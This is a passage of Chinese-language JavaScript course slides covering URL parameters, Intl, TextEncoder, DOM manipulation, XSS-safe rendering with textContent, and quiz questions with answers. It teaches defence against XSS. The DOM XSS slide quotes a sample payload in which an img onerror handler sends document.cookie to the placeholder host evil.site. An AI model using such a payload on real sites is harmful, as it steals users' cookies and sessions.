// 1. 解析目前頁面查詢字串 ?cat=dom&q=xss&tag=a&tag=b
const params = new URLSearchParams(window.location.search);
const cat = params.get('cat') ?? 'all';
const allTags = params.getAll('tag'); // ['a', 'b']

// 2. 完整網址一律經由 new URL() 操作（自動安全百分比編碼）
const api = new URL('https://api.example.com/tasks');
api.searchParams.set('cat', 'dom');
api.searchParams.set('q', 'C++ & JS');
// ➔ https://api.example.com/tasks?cat=dom&q=C%2B%2B+%26+JS

// 3. 同步篩選條件至網址列（不重新整理頁面）
history.replaceState(null, '', `?${params.toString()}`);
```

</div>
</div>
<div class="callout">
📌 <strong>防雷提醒：</strong>切勿將完整網址 <code>'https://...?a=1'</code> 直接傳入 <code>new URLSearchParams()</code>（會把協定當作第一個鍵名！）；完整網址務必透過 <code>new URL(fullUrl).searchParams</code> 存取。
</div>
</div>

<!--
ES2024 正式將 Object.groupBy() 與 Map.groupBy() 納入標準函式庫，以極高可讀性取代反覆手寫的 reduce 分組樣板。Object.groupBy() 刻意回傳原型為 null 的物件 (Object.create(null))，因此即便資料鍵名包含 constructor 或 toString 也不會與 Object.prototype 衝突；但也正因無原型，檢查鍵是否存在時必須呼叫 Object.hasOwn()。另一方面，WHATWG URL Standard 提供的 URL 與 URLSearchParams 遵循 application/x-www-form-urlencoded 編碼規則，能正確保留值中內含的等號（例如 Base64 尾端 ==）並原生支援多值鍵 getAll()，徹底取代脆弱的字串 split('&') 解析邏輯。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 4.3 現代文字與二進位原語：`Intl` 國際化與 `TextEncoder`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 原生國際化格式：`Intl` API（零外部套件）

```javascript
// 1. 貨幣與數字千分位格式（取代手寫正規表達式）
const twd = new Intl.NumberFormat('zh-TW', {
  style: 'currency',
  currency: 'TWD',
  maximumFractionDigits: 0,
});
twd.format(12850); // 'NT$12,850'

// 2. 日期時間與相對時間格式（取代笨重 moment.js）
const dt = new Intl.DateTimeFormat('zh-TW', {
  dateStyle: 'medium',
  timeStyle: 'short',
});
dt.format(new Date('2026-10-15T14:30:00'));

const rtf = new Intl.RelativeTimeFormat('zh-TW', { numeric: 'auto' });
rtf.format(-1, 'day'); // '昨天'
```

</div>
<div class="card">

### UTF-8 位元組編碼：`TextEncoder` / `TextDecoder`

```javascript
// 將 JS 字串 (UTF-16) 轉為標準 UTF-8 位元組陣列 (Uint8Array)
const encoder = new TextEncoder();
const bytes = encoder.encode('網頁 Web 🚀');
console.log(bytes.byteLength); // 15 bytes（中文字 3B、Emoji 4B）

// 還原 UTF-8 位元組流（適用 fetch Stream、WebCrypto 雜湊）
const decoder = new TextDecoder('utf-8');
const text = decoder.decode(bytes); // '網頁 Web 🚀'
```

- **常見實務應用**：
  - 精確計算 API payload 的 **UTF-8 位元組大小**（不同於 `str.length`）。
  - 搭配 `crypto.subtle.digest('SHA-256', bytes)` 計算密碼學雜湊。
  - 逐塊解碼 `fetch()` 的 `ReadableStream` 串流回應（如 AI 串流打字輸出）。

</div>
</div>
<div class="callout">
💡 <strong>瘦身現代前端：</strong>善用內建 <code>Intl.*</code>、<code>structuredClone()</code>、<code>URLSearchParams</code> 與 <code>TextEncoder</code>，可移除過去動輒數十 KB 的第三方工具套件，顯著加速載入。
</div>
</div>

<!--
瀏覽器平台近年持續吸收過去仰賴第三方函式庫（如 Moment.js、Lodash）的核心能力。ECMA-402 國際化標準 (Intl) 提供高效能的本地化數字、貨幣、日期、相對時間、清單 (Intl.ListFormat) 與排序比較器 (Intl.Collator)，且支援多語系規則而不增加任何前端打包體積（建議重複使用實例以獲得最佳效能）。在底層資料交換與安全運算上，JavaScript 字串內部採 UTF-16 編碼單元（導致 Emoji 的 .length 為 2 且與網路傳輸之 UTF-8 位元組長度不符），TextEncoder 與 TextDecoder 則是銜接字串與 Uint8Array 二進位緩衝區的現代標準橋樑，廣泛應用於串流 API 與 Web Crypto 介面。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 概念核對問答 (CCQ 3)

<div class="ccq-columns">
<div class="ccq-text">

檢視下方現代 JavaScript 資料處理程式碼，關於變數 `a`、`b`、`c` 與網址結果之敘述，何者<strong>正確</strong>？

```javascript
const a = [{ id: 1, p: 2 }, { id: 2, p: 5 }];
const b = a.toSorted((x, y) => y.p - x.p);
const c = structuredClone(a);
const u = new URL('https://ex.edu/q?tag=js');
u.searchParams.set('tag', 'dom');
console.log(a[0].id, b[0].id, a[0] === b[1], a[0] === c[0], u.search);
```

- **A.** 輸出 `2 2 true false '?tag=js&tag=dom'`，因為 `toSorted()` 就地重排陣列且 `set()` 會追加同名參數。
- **B.** 輸出 `1 2 true false '?tag=dom'`，因為 `toSorted()` 淺複製新陣列、`structuredClone()` 深複製物件且 `set()` 會覆寫同名鍵。
- **C.** 輸出 `1 2 false false '?tag=dom'`，因為 `toSorted()` 與 `structuredClone()` 皆會遞迴深複製陣列內每個物件。
- **D.** 執行時拋出 `DataCloneError`，因為 `structuredClone()` 無法複製包含純物件元素的陣列結構。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">📦</div>
<strong>CCQ 3</strong><br>
<code>toSorted()</code> 淺複製<br>
<code>structuredClone()</code><br>
<code>URLSearchParams</code>
</div>
</div>
</div>

<!--
本題整合評估 4.3 節三個關鍵現代原語的精確語意：(1) a.toSorted(...) 不變異原陣列 a（故 a[0].id 維持 1，新陣列 b[0].id 為 2），但屬於淺層陣列複製，排序後位於 b[1] 的元素與 a[0] 仍指向同一物件實例，因此 a[0] === b[1] 為 true；(2) structuredClone(a) 遞迴深拷貝陣列與其所有純物件元素，c[0] 為獨立新物件，故 a[0] === c[0] 為 false；(3) URLSearchParams.prototype.set('tag', 'dom') 會取代既有全部同名鍵 'tag'（若要保留舊值並追加須用 append()），故 u.search 為 '?tag=dom'。正確答案為 B。
-->

---
<!-- _class: lead -->
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

# 4.4 DOM 深入操作、安全渲染與樣式互動
### Deep DOM Manipulation, XSS-Safe Rendering & Clean CSS Bridging

> DOM 是 JavaScript 與使用者畫面互動的唯一橋樑，也是用戶端資安防禦（防禦 XSS）的第一道防線。

<!--
本節為第四章第四單元（第 26 至 33 頁），系統化講授瀏覽器文件物件模型 (DOM) 的現代操作工程：靜態與動態節點集合的差異及 DOM 樹走訪、高效批次建構節點（createElement、template、DocumentFragment 與原子替換 replaceChildren）、DOM 型跨站腳本攻擊 (DOM XSS) 原理與互動攻防模擬器、HTML 屬性與 DOM 屬性同步機制，以及透過 CSS 自訂屬性與原生 dialog 維持關注點分離，最後以 CCQ 4 檢核學習成效。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 4.4 DOM 選取與走訪：靜態 `NodeList` vs 動態 `HTMLCollection`

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### DOM 樹狀走訪四大核心軸線

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 176" width="100%" role="img" aria-label="DOM 元素走訪方向示意圖：closest 與 parentElement 向上、children 向下、previous 與 nextElementSibling 橫向" style="max-height:178px;display:block;">
  <rect x="148" y="8" width="164" height="34" rx="7" fill="#f0fdfa" stroke="#0d9488" stroke-width="1.8"/>
  <text x="230" y="30" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">ul#task-list (祖先)</text>

  <rect x="148" y="64" width="164" height="38" rx="7" fill="#ccfbf1" stroke="#0f766e" stroke-width="2.2"/>
  <text x="230" y="88" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">li.task-item (當前 el)</text>

  <rect x="8" y="66" width="108" height="34" rx="7" fill="#f8fafc" stroke="#94a3b8" stroke-width="1.5"/>
  <text x="62" y="88" text-anchor="middle" font-size="11" fill="#334155">prevSibling</text>

  <rect x="344" y="66" width="108" height="34" rx="7" fill="#f8fafc" stroke="#94a3b8" stroke-width="1.5"/>
  <text x="398" y="88" text-anchor="middle" font-size="11" fill="#334155">nextSibling</text>

  <rect x="96" y="130" width="116" height="34" rx="7" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="154" y="152" text-anchor="middle" font-size="11.5" fill="#0c4a6e">span.title</text>

  <rect x="248" y="130" width="116" height="34" rx="7" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="306" y="152" text-anchor="middle" font-size="11.5" fill="#0c4a6e">button.del</text>

  <g stroke="#0f766e" stroke-width="1.8" fill="none">
    <path d="M230 64 L230 44"/>
    <path d="M148 83 L118 83 M312 83 L342 83"/>
    <path d="M202 102 L166 128 M258 102 L294 128"/>
  </g>
  <text x="320" y="54" font-size="10.5" font-weight="700" fill="#0f766e">parentElement / closest()</text>
  <text x="230" y="122" text-anchor="middle" font-size="10.5" font-weight="700" fill="#0369a1">children</text>
</svg>
</div>

- 一律使用 **Element 專用屬性**（`children`、`parentElement`、`nextElementSibling`），避開 `childNodes` / `nextSibling` 抓到換行空白 `#text` 節點！

</div>
<div class="card">

### 靜態 `NodeList` vs 動態 `HTMLCollection`

| 比較項目 | `querySelectorAll()` ✅ | `getElementsByClassName()` |
| :--- | :--- | :--- |
| **集合型別** | **靜態 `NodeList`** (快照) | **動態 `HTMLCollection`** |
| **支援 `.forEach()`** | ✅ 直接支援 | ❌ 不支援（須轉陣列） |
| **迴圈增刪節點** | 索引穩定、零漏項 | 長度即時變動、極易漏項 ⚠️ |
| **選擇器能力** | 支援完整 CSS 選擇器 | 僅單一類別／標籤名 |

```javascript
const list = document.querySelector('#task-list');
const items = list.querySelectorAll('li[data-id]');
// 向上搜尋最近符合祖先（事件委派核心）
const card = clickedNode.closest('li[data-id]');
```

</div>
</div>
<div class="callout">
💡 <strong>選取器工程準則：</strong>優先使用 <code>querySelector</code> / <code>querySelectorAll</code> 搭配語意化 <code>id</code> 或 <code>data-*</code> 屬性（而非易隨視覺改動的 CSS class 名稱）解耦行為與外觀。
</div>
</div>

<!--
瀏覽器將 HTML 文件解析為包含 Element、Text、Comment 與 Document 等多種節點類型的 DOM 樹。新手常見錯誤是使用 childNodes 或 nextSibling 進行走訪，結果意外讀到 HTML 縮排產生的換行空白 Text Node；現代開發應一律改用僅回傳元素節點的 parentElement、children、firstElementChild 與 nextElementSibling。此外，querySelectorAll() 回傳的是「靜態快照 NodeList」，在迴圈中修改或移除 DOM 元素不會導致集合索引位移或無窮迴圈，且內建 forEach()，遠較舊式 getElementsByTagName() 與 getElementsByClassName() 所回傳之動態 HTMLCollection 安全且高效。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 4.4 高效建立與更新節點：`<template>`、`DocumentFragment` 與 `replaceChildren()`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 結構化建立：`createElement()` 與 `<template>`

```html
<!-- HTML 宣告惰性樣板：內容不會預先渲染或載入圖片 -->
<template id="task-row-tpl">
  <li class="task-item">
    <span class="task-title"></span>
    <button type="button" data-action="delete">刪除</button>
  </li>
</template>
```

```javascript
const tpl = document.querySelector('#task-row-tpl');
function buildTaskNode(task) {
  const frag = tpl.content.cloneNode(true); // 深複製樣板
  const li = frag.querySelector('li');
  li.dataset.id = task.id;
  frag.querySelector('.task-title').textContent = task.title;
  return frag;
}
```

</div>
<div class="card">

### 批次提交與單次原子更新 `replaceChildren()`

```javascript
function renderTasks(listEl, tasks) {
  // 方案 A：DocumentFragment 離屏組裝，單次掛載避免反覆 Reflow
  const batch = document.createDocumentFragment();
  for (const task of tasks) {
    batch.append(buildTaskNode(task));
  }
  // 單次原子清空並插入所有新節點，零 HTML Parser 開銷！
  listEl.replaceChildren(batch);
}

// 清空容器現代寫法（取代 listEl.innerHTML = ''）
listEl.replaceChildren();
```

- **為什麼避免迴圈內逐筆改 DOM？** 頻繁交錯讀寫版面會觸發**強制同步版面重排 (Layout Thrashing)**，批次提交可將多次重繪收斂為單次更新。

</div>
</div>
<div class="callout">
✅ <strong>現代插入 API 家族：</strong>優先使用 <code>append()</code>、<code>prepend()</code>、<code>before()</code>、<code>after()</code>、<code>remove()</code> 與 <code>replaceChildren()</code>，全面淘汰舊式 <code>parentNode.removeChild()</code>。
</div>
</div>

<!--
大規模更新 DOM 清單時，必須同時兼顧結構可讀性與瀏覽器渲染管線效能。HTML5 <template> 元素的內容在文件載入時處於惰性 (Inert) 狀態，不會執行腳本、不載入媒體資源亦不佔用版面，透過 tpl.content.cloneNode(true) 複製後再以 textContent 填入資料，能將 HTML 結構與資料綁定優雅分離。DocumentFragment 則是輕量級的離屏節點容器，將多筆新元素先彙集於 Fragment 後，再透過 Element.prototype.replaceChildren(batch) 一次原子提交至真實 DOM 樹：不僅避免清空與插入之間的空窗閃爍、符合 Trusted Types 安全規範，更能將所有子節點異動合併為單一 MutationObserver 紀錄。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 4.4 安全第一：`textContent` vs `innerHTML` 與 DOM XSS 攻擊面

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ❌ 危險匯入點 (DOM Sinks)：`innerHTML`

```javascript
// 若 task.title 來自使用者輸入、URL 參數或外部 API：
// '<img src=x onerror=fetch("https://evil.site/?c="+document.cookie)>'
listEl.innerHTML += `<li>${task.title}</li>`;
```

- **三大致命後果**：
  1. **DOM XSS 腳本執行**：攻擊者程式碼以同源權限執行，可竊取 `localStorage` 憑證、非 `HttpOnly` Cookie 或冒充使用者發送 API 請求。
  2. **違反嚴格 CSP / Trusted Types**：企業級安全政策會直接阻擋未授權的 `innerHTML` 字串指派。
  3. **效能與監聽器崩毀**：`+=` 會把現有全部子樹重新序列化再反解析，銷毀所有子節點狀態與事件監聽器！

</div>
<div class="card">

### ✅ 安全替代與防禦邊界

| 需求場景 | 正確安全作法 |
| :--- | :--- |
| **顯示任何文字資料** | 一律 `el.textContent = str`（永遠產出 `#text` 節點） |
| **清空容器** | `el.replaceChildren()`（勿寫 `innerHTML = ''`） |
| **設定連結網址** | 驗證 `new URL(u).protocol` 僅允許 `https:` / `http:`（阻擋 `javascript:`！） |
| **必須渲染富文本 HTML** | 先經可信淨化器（如 DOMPurify / 原生 Sanitizer API）嚴格白名單過濾 |

```javascript
// 安全文字寫入 + URL 協定白名單防禦
link.textContent = item.label;
const parsed = new URL(item.href, window.location.origin);
if (parsed.protocol === 'https:' || parsed.protocol === 'http:') {
  link.href = parsed.href;
}
```

</div>
</div>
<div class="callout">
🛡️ <strong>零信任原則：</strong>永遠假設所有來自表單輸入、<code>URLSearchParams</code>、<code>localStorage</code> 與第三方 API 的字串都可能暗藏惡意負載，一律走 <code>textContent</code>。
</div>
</div>

<!--
DOM 型跨站腳本攻擊 (DOM-based Cross-Site Scripting, DOM XSS) 是 OWASP Top 10 長期名列前茅的用戶端高危漏洞。當不受信任的來源 (Sources，如使用者輸入、location.search 或遠端 JSON) 未經淨化便流入會觸發 HTML 解析或腳本執行的匯入點 (Sinks，如 innerHTML、outerHTML、insertAdjacentHTML、document.write 或未驗證協定的 a.href) 時，攻擊即可得逞。使用 document.createElement() 搭配 textContent 與 replaceChildren() 是最根本的結構化防禦，因為瀏覽器永遠只建立不可執行的 Text 節點。若業務確實需要呈現使用者撰寫的富文本 HTML，則必須於寫入前經過嚴格白名單 HTML 淨化器過濾，並配合 HTTP Content-Security-Policy (CSP) 標頭形成縱深防禦。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 互動實驗室：DOM XSS 攻防模擬 (innerHTML vs. textContent)

<div class="web-lab-stage" id="ch04-xss-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn" data-payload="Alice">正常輸入: Alice</button>
<button type="button" class="web-lab-btn" data-payload="&lt;b&gt;Hello&lt;/b&gt;">HTML 標籤: &lt;b&gt;Hello&lt;/b&gt;</button>
<button type="button" class="web-lab-btn is-active" data-payload="&lt;img src=x onerror=alert('XSS')&gt;">XSS 攻擊: &lt;img src=x onerror=alert('XSS')&gt;</button>
</div>
<div style="display:flex;align-items:center;gap:10px;">
<span style="font-size:14px;font-weight:700;color:#134e4a;white-space:nowrap;">模擬使用者輸入：</span>
<input type="text" class="web-lab-input" data-xss-input value="&lt;img src=x onerror=alert('XSS')&gt;" aria-label="模擬使用者輸入字串" />
</div>
<div class="web-lab-grid">
<div class="web-lab-panel" style="border-top-color:#dc2626;">
<h3>⚠️ 危險：<code>el.innerHTML = userInput</code></h3>
<div><span class="web-lab-badge is-danger" data-xss-unsafe-badge>🚨 XSS Executed! Cookie/Session 面臨外洩風險</span></div>
<div data-xss-unsafe-preview style="background:#fff5f5;border:1.5px solid #fca5a5;border-radius:8px;padding:10px 12px;min-height:54px;font-size:14px;">
<span style="display:inline-block;padding:2px 7px;background:#fee2e2;color:#991b1b;border-radius:5px;font-weight:700;margin-right:6px;">🖼️ [Broken img: src=x]</span>
<span style="color:#b91c1c;font-weight:700;">⚡ 觸發 onerror 惡意腳本！</span>
</div>
<div class="web-lab-console" data-xss-unsafe-tree style="min-height:76px;">&lt;li&gt;
  └─ &lt;img src=x onerror=alert('XSS')&gt;  ← ⚠️ HTML Parser 解析並執行腳本!</div>
</div>
<div class="web-lab-panel">
<h3>✅ 安全：<code>el.textContent = userInput</code></h3>
<div><span class="web-lab-badge" data-xss-safe-badge>✅ Safe TextNode Only（純文字節點，零 XSS）</span></div>
<div data-xss-safe-preview style="background:#f0fdfa;border:1.5px solid #99f6e4;border-radius:8px;padding:10px 12px;min-height:54px;font-family:'Fira Code',monospace;font-size:13.5px;color:#0f172a;word-break:break-all;">&lt;img src=x onerror=alert('XSS')&gt;</div>
<div class="web-lab-console" data-xss-safe-tree style="min-height:76px;">&lt;li&gt;
  └─ #text "&lt;img src=x onerror=alert('XSS')&gt;"  ← ✅ 僅建立純文字節點</div>
</div>
</div>
<div class="callout" style="font-size:15px;padding:9px 14px;">
🛡️ <strong>攻防核心：</strong><code>innerHTML</code> 會啟動瀏覽器 HTML Parser 並建立可執行的元素節點；<code>textContent</code> 與 <code>replaceChildren()</code> 永遠只產出不可執行的 <code>#text</code> 節點，從根源切斷 DOM XSS。
</div>
</div>

<!--
本互動實驗室以安全沙盒方式即時對比 DOM 危險匯入點 (DOM Sink) innerHTML 與安全介面 textContent 在面對三種典型輸入（一般純文字、無害格式標籤與惡意事件屬性注入）時的解析樹差異。在真實瀏覽器環境中，當攻擊者於表單、留言板或網址查詢參數植入帶有 onerror、onload 或 javascript: 協定的負載時，innerHTML 會將該字串送交 HTML 解析器並建構對應元素與事件處理器，導致惡意腳本在受害者的同源權限下執行，進而竊取未設 HttpOnly 之 Cookie、localStorage 憑證或偽造 API 請求。相反地，textContent 僅修改或建立單純的 Text Node，所有尖括號與引號皆保留為字面字元而不被解析為標籤。為維護教學環境安全，左側面板以靜態詞法模式比對模擬解析結果，絕不在投影片中實際執行不受信任腳本。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 4.4 HTML 屬性、DOM 屬性、`dataset` 與 `classList`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### HTML Attribute vs DOM Property 同步差異

| 構面 | HTML Attribute (`getAttribute`) | DOM Property (`el.prop`) |
| :--- | :--- | :--- |
| **型別** | 永遠為**字串**或 `null` | 具強型別（`boolean`、`number`、物件） |
| **表單 `value`** | 僅代表**初始預設值** ⚠️ | 反映**使用者當前即時輸入** ✅ |
| **布林屬性** | 存在即真（`disabled=""`） | `btn.disabled = true / false` ✅ |

```javascript
// <input id="q" value="init" type="checkbox" checked>
input.value;                  // 讀使用者輸入的最新字串
input.getAttribute('value');  // 仍是初始值 'init'！
checkbox.checked = false;     // 切勿用 setAttribute('checked', 'false')!
```

</div>
<div class="card">

### `dataset` 資料鉤子與 `classList` 狀態切換

```javascript
// HTML: <li class="task-item" data-task-id="t-101" data-status="todo">
// 連字號 data-task-id 自動轉為駝峰命名 dataset.taskId
const id = itemEl.dataset.taskId;        // 't-101'
itemEl.dataset.status = 'done';          // 雙向同步 HTML 屬性

// 以 classList 操控視覺類別（取代容易出錯的字串拼接）
banner.classList.add('is-visible', 'is-ready');
banner.classList.remove('is-loading');
banner.classList.toggle('is-warn', hasError); // 第二參數強制指定真偽!
banner.classList.replace('is-todo', 'is-done');
```

- **關注點分離**：以 `data-*` 儲存程式邏輯識別碼與狀態，讓 CSS class 專注於視覺樣式。

</div>
</div>
<div class="callout">
⚠️ <strong>常見誤區：</strong>布林屬性（<code>disabled</code>、<code>checked</code>、<code>hidden</code>）若執行 <code>setAttribute('disabled', 'false')</code> 反而會啟用停用狀態！一律直接設定 DOM Property <code>btn.disabled = false</code>。
</div>
</div>

<!--
理解 HTML Attribute（標記原始碼中的靜態屬性）與 DOM Property（記憶體中 JavaScript 元素實例的動態屬性）的差異，能避免大量表單與狀態臭蟲。對於 id、title 等標準屬性，兩者維持雙向同步；但對於表單輸入值 value 與核取框 checked，HTML Attribute 僅對應 defaultValue 與 defaultChecked 初始值，使用者鍵入文字或勾選後只會更新 DOM Property。至於自訂資料屬性 data-*，DOMStringMap 介面 (element.dataset) 自動負責 kebab-case 與 camelCase 雙向映射；搭配 classList.toggle(cls, force) 的布林第二參數，即可取代繁瑣的 if/else 樣式增刪邏輯。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 4.4 潔淨 JS ⇄ CSS 溝通：CSS 變數、原生 `<dialog>` 與 `inert`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 用 CSS 變數傳遞動態狀態（禁硬寫視覺樣式）

```javascript
// ✅ JS 只負責計算數值並寫入語意化 CSS Custom Property
const rate = Math.round((done / total) * 100);
progressBar.style.setProperty('--progress', `${rate}%`);
```

```css
/* 視覺漸層、響應式寬度與過渡動畫全權留在 CSS 管理 */
.progress-fill {
  width: var(--progress, 0%);
  background: linear-gradient(90deg, #0d9488, #14b8a6);
  transition: width 0.25s ease;
}
```

- **優點**：避免在 JS 內散落 `el.style.color` / `el.style.padding`；CSS 依然能搭配媒體查詢與暗色主題自由覆寫。

</div>
<div class="card">

### 驅動原生 `<dialog>` 與背景 `inert` 屬性

```html
<!-- 原生 modal 內建無障礙語意，不需額外寫 role/aria-modal -->
<dialog id="task-dialog" closedby="any"
  aria-labelledby="dialog-title">
  <form method="dialog">...</form>
</dialog>
```

```javascript
dialog.showModal(); // 自動進 Top Layer、背景惰性化、Esc 關閉、焦點歸位
dialog.addEventListener('close', () => {
  const action = dialog.returnValue;
  dialog.returnValue = ''; // 重設避免下次誤讀舊值
});

// 非模態抽屜開啟時，可用 inert 屬性讓主內容暫時不可點擊與聚焦
mainContent.inert = drawerIsOpen;
```

</div>
</div>
<div class="callout">
💡 <strong>無障礙與捲動細節：</strong>搭配 <code>dialog:modal</code> 與 <code>dialog::backdrop</code> 設定 <code>overscroll-behavior: contain</code> 防止背景頁面誤捲動；<code>inert</code> 同時阻擋滑鼠、鍵盤 Tab 與螢幕報讀器操作。
</div>
</div>

<!--
在現代前端工程中，JavaScript 與 CSS 的互動介面應盡可能保持精簡且語意化：離散狀態透過 classList 或 data-state 切換，連續數值（如進度百分比、游標座標、捲動比例）則透過 element.style.setProperty() 注入 CSS Custom Properties，使所有視覺呈現與動畫曲線維持在樣式表單一真相來源中。對於彈跳對話框與側邊抽屜，原生 <dialog> 的 showModal() 直接提供 Top Layer 堆疊（免除 z-index 戰爭）、背景自動惰性化、焦點圈限與關閉焦點復原；而在實作自訂遮罩或載入鎖定時，HTML 全域屬性 inert 則以單行程式碼取代過去繁雜的 tabindex="-1" 與 aria-hidden 同步管理。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 互動實驗室：<code>dataset</code>、<code>classList</code> 與 CSS 變數雙向同步成品

<div class="web-lab-stage" id="ch04-dom-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-dom-status="todo">data-status="todo"</button>
  <button type="button" class="web-lab-btn" data-dom-status="active">data-status="active"</button>
  <button type="button" class="web-lab-btn" data-dom-status="done">data-status="done"</button>
  <span style="font-size:13px;font-weight:700;color:#134e4a;margin-left:8px;">進度 (--progress)：</span>
  <input id="dom-sl-rate" type="range" min="0" max="100" step="5" value="65" style="width:150px;accent-color:#0d9488;cursor:pointer;">
  <span class="web-lab-badge" id="dom-val-rate">65%</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
  <h3>🖥️ 即時畫面成品（CSS 依 <code>data-*</code> 與 <code>--progress</code> 自動變裝）</h3>
  <div id="dom-live-card" data-status="todo" style="border:2px solid #94a3b8;border-radius:10px;padding:12px 14px;background:#ffffff;transition:all 0.2s ease;">
    <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px;">
      <strong id="dom-live-title" style="color:#0f172a;font-size:15px;">Study Sprint · Lab 04 任務卡</strong>
      <span id="dom-live-pill" class="web-lab-badge">todo 待辦中</span>
    </div>
    <div style="background:#e2e8f0;height:14px;border-radius:999px;overflow:hidden;">
      <div id="dom-live-fill" style="width:65%;height:100%;background:linear-gradient(90deg,#0d9488,#14b8a6);transition:width 0.2s ease;"></div>
    </div>
    <div style="font-size:12px;color:#64748b;margin-top:6px;" id="dom-live-caption">目前寬度由 style.setProperty('--progress', '65%') 驅動</div>
  </div>
</div>
<div class="web-lab-panel">
  <h3>⚙️ JS 只改語意狀態，不硬寫樣式</h3>
  <div class="web-lab-console" id="dom-lab-console" style="min-height:112px;"></div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    💡 <strong>關注點分離實證：</strong>JS 只需維護 <code>dataset.status</code>、<code>classList</code> 與 <code>--progress</code>；卡片框線色、徽章文字色與漸層全權留給 CSS 控制。
  </div>
</div>
</div>
</div>

<!--
本互動實驗室示範乾淨的「JavaScript 與 CSS 雙向協作契約」。學習者點擊三種任務狀態鈕並拖曳進度條拉桿時，JavaScript 並未手動指派 card.style.borderColor 或 card.style.backgroundColor，而是僅透過 element.dataset.status 更新語意資料屬性、以 classList 同步狀態類別，並透過 style.setProperty('--progress', ...) 注入連續百分比數值；所有視覺呈現由 CSS 屬性選擇器與 var(--progress) 即時接手渲染，完美呈現低耦合、易維護且支援深色模式的工程介面邊界。
-->

---
<!-- header: '4.4 DOM 深入操作、安全渲染與樣式' -->

## 概念核對問答 (CCQ 4)

<div class="ccq-columns">
<div class="ccq-text">

某開發者需要清空 `<ul id="list">` 並安全渲染來自外部 API 的使用者留言陣列 `comments`（含未知文字），下列哪一種實作方式<strong>同時兼具 DOM XSS 防禦、高效批次更新與避免動態集合漏項</strong>？

- **A.** 以 `getElementsByTagName('li')` 逐一移除舊節點，再用 `list.innerHTML +=` 串接樣板字串寫入每筆留言。
- **B.** 以 `list.innerHTML = ''` 清空容器後，使用 `insertAdjacentHTML('beforeend', ...)` 批次插入所有留言 HTML。
- **C.** 以 `createElement('li')` 搭配 `li.textContent = msg` 建立節點陣列，最後呼叫 `list.replaceChildren(...nodes)` 原子替換。
- **D.** 以 `querySelectorAll('li')` 取得靜態節點清單後，在迴圈中直接把每筆留言指派給現有節點的 `outerHTML` 屬性。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🛡️</div>
<strong>CCQ 4</strong><br>
<code>textContent</code> 防禦<br>
<code>replaceChildren()</code><br>
靜態 vs 動態集合
</div>
</div>
</div>

<!--
本題綜合檢驗 4.4 節 DOM 安全性與操作效能的三大準則。選項 A 使用動態 HTMLCollection (getElementsByTagName) 在刪除過程容易因索引前移造成漏刪，且 innerHTML += 存在嚴重 DOM XSS 與 O(N 平方) 重編效能問題。選項 B 的 insertAdjacentHTML 屬於會啟動 HTML 解析器的危險匯入點 (DOM Sink)，未淨化外部字串同樣引發 DOM XSS。選項 D 的 outerHTML 亦會解析 HTML 導致 XSS，且無法動態增減留言筆數。唯有選項 C 以 createElement 建構結構、textContent 確保留言僅作為不可執行之純文字節點，並透過 replaceChildren(...nodes) 一次原子完成清空與批次插入。正確答案為 C。
-->

---
<!-- _class: lead -->
<!-- header: '4.5 事件驅動、表單與效能節流' -->

# 4.5 事件驅動架構、表單處理與效能節流
### Event-Driven Architecture, Forms, Custom Events & Rate Limiting

> 透過標準事件生命週期、`O(1)` 事件委派與 Debounce/Throttle 控管，打造流暢且零記憶體洩漏的互動介面。

<!--
本節為第四章第五單元（第 34 至 41 頁），深入剖析瀏覽器事件驅動架構：從 addEventListener 進階選項與 AbortController 生命週期清理起步，完整圖解捕獲、目標與冒泡三階段傳播，建立 O(1) 事件委派模式並透過互動模擬器實作驗證；接著探討實務必備的 FormData 表單處理、鍵盤無障礙互動、CustomEvent 發布訂閱解耦以及高頻事件的 Debounce 與 Throttle 節流演算法，最後以 CCQ 5 檢核。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 4.5 `addEventListener()` 架構、選項與 `AbortController` 清理

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 為何禁用行內 `onclick="..."`？

- ❌ **違反嚴格 CSP**：行內腳本會被 Content Security Policy 阻擋。
- ❌ **單一處理器覆蓋**：DOM Level 0 `el.onclick = fn` 後設者直接覆蓋前者。
- ✅ **`addEventListener(type, fn, options)` 關鍵選項**：

| 選項 | 行為與工程用途 |
| :--- | :--- |
| `{ once: true }` | 觸發一次後自動解除綁定（如轉場結束） |
| `{ passive: true }` | 承諾不呼叫 `preventDefault()`，加速觸控／捲動渲染 |
| `{ capture: true }` | 改於捕獲下行階段先行攔截事件 |
| `{ signal }` | 綁定 `AbortSignal`，一次批量撤銷多個監聽器 ✅ |

</div>
<div class="card">

### 用 `AbortController` 優雅清理多組監聽器

```javascript
// 元件掛載時建立單一控制器，無須記憶每個匿名回呼參考！
